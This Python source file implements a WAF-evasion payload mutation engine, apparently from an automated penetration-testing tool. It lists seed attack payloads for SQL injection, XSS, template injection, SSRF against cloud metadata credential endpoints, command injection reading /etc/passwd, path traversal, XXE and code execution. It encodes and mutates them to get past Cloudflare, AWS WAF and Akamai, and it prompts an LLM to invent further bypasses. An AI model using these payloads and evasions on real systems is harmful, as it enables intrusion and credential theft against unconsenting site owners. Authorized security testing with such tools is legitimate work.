"""WAF-Aware Mutation Engine — adaptive payload mutation against WAFs.

Supports mutation strategies for:
- Cloudflare, AWS WAF, Akamai, Imperva, ModSecurity
- Encoding matrix: URL, double-URL, Base64, Unicode, null bytes
- Context-aware payload generation via LLM
"""

from __future__ import annotations

import base64
import random
import urllib.parse
from dataclasses import dataclass, field
from typing import Optional


@dataclass
class Payload:
    raw: str
    encoded: str
    category: str  # sqli, xss, ssti, ssrf, cmdi, lfi, xxe, rce
    encoding: str  # none, url, double_url, base64, unicode, hex, null_byte
    mutation: str  # description of what mutation was applied
    waf_target: str = ""  # which WAF this is designed to bypass


# Seed payloads per vulnerability class
SEED_PAYLOADS: dict[str, list[str]] = {
    "sqli": [
        "' OR 1=1--", "' UNION SELECT NULL--", "1' AND SLEEP(5)--",
        "' OR ''='", "1; WAITFOR DELAY '0:0:5'--", "' AND 1=CONVERT(int,@@version)--",
        "' AND EXTRACTVALUE(1,CONCAT(0x7e,VERSION()))--",
        "') OR ('1'='1", "' AND (SELECT * FROM (SELECT(SLEEP(5)))a)--",
    ],
    "xss": [
        "<script>alert(1)</script>", "<img src=x onerror=alert(1)>",
        "<svg onload=alert(1)>", "javascript:alert(1)", "\"><img src=x onerror=alert(1)>",
        "<details open ontoggle=alert(1)>", "<math><mtext><table><mglyph><style><!--</style><img src=x onerror=alert(1)>",
        "'-alert(1)-'", "<iframe srcdoc='<script>alert(1)</script>'>",
    ],
    "ssti": [
        "{{7*7}}", "${7*7}", "<%= 7*7 %>", "#{7*7}",
        "{{config}}", "{{self.__class__.__mro__}}",
        "${T(java.lang.Runtime).getRuntime().exec('id')}",
        "{{''.__class__.__mro__[2].__subclasses__()}}",
    ],
    "ssrf": [
        "http://169.254.169.254/latest/meta-data/", "http://127.0.0.1:80",
        "http://[::1]", "http://0x7f000001", "http://localhost:8080",
        "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
        "http://metadata.google.internal/computeMetadata/v1/",
        "gopher://127.0.0.1:25/", "dict://127.0.0.1:11211/",
    ],
    "cmdi": [
        "; id", "| id", "$(id)", "`id`", "|| id",
        "; cat /etc/passwd", "| cat /etc/passwd",
        "\nid\n", "& id &", "%0aid",
    ],
    "lfi": [
        "../../../etc/passwd", "....//....//....//etc/passwd",
        "..%252f..%252f..%252fetc/passwd", "/etc/passwd%00",
        "php://filter/convert.base64-encode/resource=/etc/passwd",
        "file:///etc/passwd", "/proc/self/environ",
        "..\\..\\..\\windows\\system32\\drivers\\etc\\hosts",
    ],
    "xxe": [
        '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>',
        '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">]><foo>&xxe;</foo>',
    ],
    "rce": [
        "__import__('os').popen('id').read()",
        "Runtime.getRuntime().exec(\"id\")",
        "eval('__import__(\"os\").popen(\"id\").read()')",
        "${Runtime.getRuntime().exec('id')}",
    ],
}


class WAFEvasionEngine:
    """Generates mutated payloads designed to bypass WAF protections."""

    def __init__(self, llm_router=None):
        self.llm_router = llm_router

    def get_seed_payloads(self, category: str) -> list[str]:
        return SEED_PAYLOADS.get(category, [])

    def mutate(self, payload: str, category: str, count: int = 10,
               waf_target: str = "") -> list[Payload]:
        """Generate mutated payload variants using encoding matrix."""
        mutations: list[Payload] = []

        # Original
        mutations.append(Payload(
            raw=payload, encoded=payload, category=category,
            encoding="none", mutation="original",
        ))

        encoders = [
            ("url", self._url_encode),
            ("double_url", self._double_url_encode),
            ("base64", self._base64_encode),
            ("unicode", self._unicode_encode),
            ("hex", self._hex_encode),
            ("null_byte", self._null_byte_inject),
            ("case_swap", self._case_swap),
            ("comment_space", self._comment_space),
            ("concat_bypass", self._concat_bypass),
            ("whitespace_variation", self._whitespace_variation),
        ]

        for enc_name, encoder in encoders:
            try:
                encoded = encoder(payload, category)
                mutations.append(Payload(
                    raw=payload, encoded=encoded, category=category,
                    encoding=enc_name, mutation=f"{enc_name} encoding",
                    waf_target=waf_target,
                ))
            except Exception:
                continue

        # WAF-specific mutations
        if waf_target:
            waf_mutations = self._waf_specific_mutations(payload, category, waf_target)
            mutations.extend(waf_mutations)

        random.shuffle(mutations)
        return mutations[:count]

    def generate_for_category(self, category: str, count: int = 20,
                               waf_target: str = "") -> list[Payload]:
        """Generate a diverse set of payloads for a vulnerability category."""
        seeds = self.get_seed_payloads(category)
        all_payloads: list[Payload] = []
        per_seed = max(1, count // len(seeds)) if seeds else count

        for seed in seeds:
            all_payloads.extend(self.mutate(seed, category, per_seed, waf_target))

        random.shuffle(all_payloads)
        return all_payloads[:count]

    async def llm_mutate(self, payload: str, category: str,
                          waf_target: str = "", context: str = "") -> list[Payload]:
        """Use LLM to generate creative payload mutations."""
        if not self.llm_router:
            return self.mutate(payload, category)

        prompt = f"""Generate 5 creative WAF bypass mutations for this {category} payload:
Original: {payload}
WAF: {waf_target or 'Unknown'}
Context: {context or 'Standard web parameter'}

Return as JSON array of strings. Each mutation should use a different evasion technique.
Focus on: encoding tricks, case manipulation, comment injection, unicode substitution,
protocol-level bypasses, and novel obfuscation."""

        try:
            response = await self.llm_router.complete(
                agent_name="specialist_default",
                messages=[{"role": "user", "content": prompt}],
                temperature=0.9,
                max_tokens=1024,
            )
            import json
            start = response.content.find("[")
            end = response.content.rfind("]") + 1
            if start >= 0 and end > start:
                raw_payloads = json.loads(response.content[start:end])
                return [
                    Payload(
                        raw=payload, encoded=p, category=category,
                        encoding="llm_creative", mutation="LLM-generated bypass",
                        waf_target=waf_target,
                    )
                    for p in raw_payloads if isinstance(p, str)
                ]
        except Exception:
            pass

        return self.mutate(payload, category)

    # --- Encoding functions ---

    def _url_encode(self, payload: str, category: str) -> str:
        return urllib.parse.quote(payload, safe="")

    def _double_url_encode(self, payload: str, category: str) -> str:
        return urllib.parse.quote(urllib.parse.quote(payload, safe=""), safe="")

    def _base64_encode(self, payload: str, category: str) -> str:
        return base64.b64encode(payload.encode()).decode()

    def _unicode_encode(self, payload: str, category: str) -> str:
        result = []
        for ch in payload:
            if ch in "<>\"'&;|(){}[]":
                result.append(f"\\u{ord(ch):04x}")
            else:
                result.append(ch)
        return "".join(result)

    def _hex_encode(self, payload: str, category: str) -> str:
        return "".join(f"%{ord(c):02x}" if not c.isalnum() else c for c in payload)

    def _null_byte_inject(self, payload: str, category: str) -> str:
        return payload + "%00"

    def _case_swap(self, payload: str, category: str) -> str:
        return "".join(
            c.upper() if random.random() > 0.5 else c.lower()
            for c in payload
        )

    def _comment_space(self, payload: str, category: str) -> str:
        if category == "sqli":
            return payload.replace(" ", "/**/")
        elif category == "xss":
            return payload.replace(" ", "%09")
        return payload.replace(" ", "%20")

    def _concat_bypass(self, payload: str, category: str) -> str:
        if category == "sqli":
            return payload.replace("SELECT", "SEL" + "ECT").replace("UNION", "UN" + "ION")
        elif category == "xss":
            return payload.replace("alert", "al\\u0065rt").replace("script", "scr\\x69pt")
        return payload

    def _whitespace_variation(self, payload: str, category: str) -> str:
        whitespace_chars = ["%09", "%0a", "%0d", "%0c", "%20", "+"]
        return payload.replace(" ", random.choice(whitespace_chars))

    def _waf_specific_mutations(self, payload: str, category: str,
                                 waf: str) -> list[Payload]:
        """Generate mutations targeting specific WAF vendors."""
        mutations: list[Payload] = []
        waf_lower = waf.lower()

        if "cloudflare" in waf_lower:
            # Cloudflare bypasses
            if category == "xss":
                mutations.append(Payload(
                    raw=payload,
                    encoded='<svg/onload="alert`1`">',
                    category=category, encoding="cloudflare_bypass",
                    mutation="Template literal + SVG for Cloudflare", waf_target=waf,
                ))
            if category == "sqli":
                mutations.append(Payload(
                    raw=payload,
                    encoded=payload.replace(" ", "/**_**/"),
                    category=category, encoding="cloudflare_bypass",
                    mutation="Comment padding for Cloudflare", waf_target=waf,
                ))

        if "aws" in waf_lower or "waf" in waf_lower:
            if category == "sqli":
                mutations.append(Payload(
                    raw=payload,
                    encoded=payload.replace("'", "%ef%bc%87"),
                    category=category, encoding="aws_bypass",
                    mutation="Fullwidth apostrophe for AWS WAF", waf_target=waf,
                ))

        if "akamai" in waf_lower:
            if category == "xss":
                mutations.append(Payload(
                    raw=payload,
                    encoded="<img src=x onerror=top['al'+'ert'](1)>",
                    category=category, encoding="akamai_bypass",
                    mutation="Property access concatenation for Akamai", waf_target=waf,
                ))

        return mutations
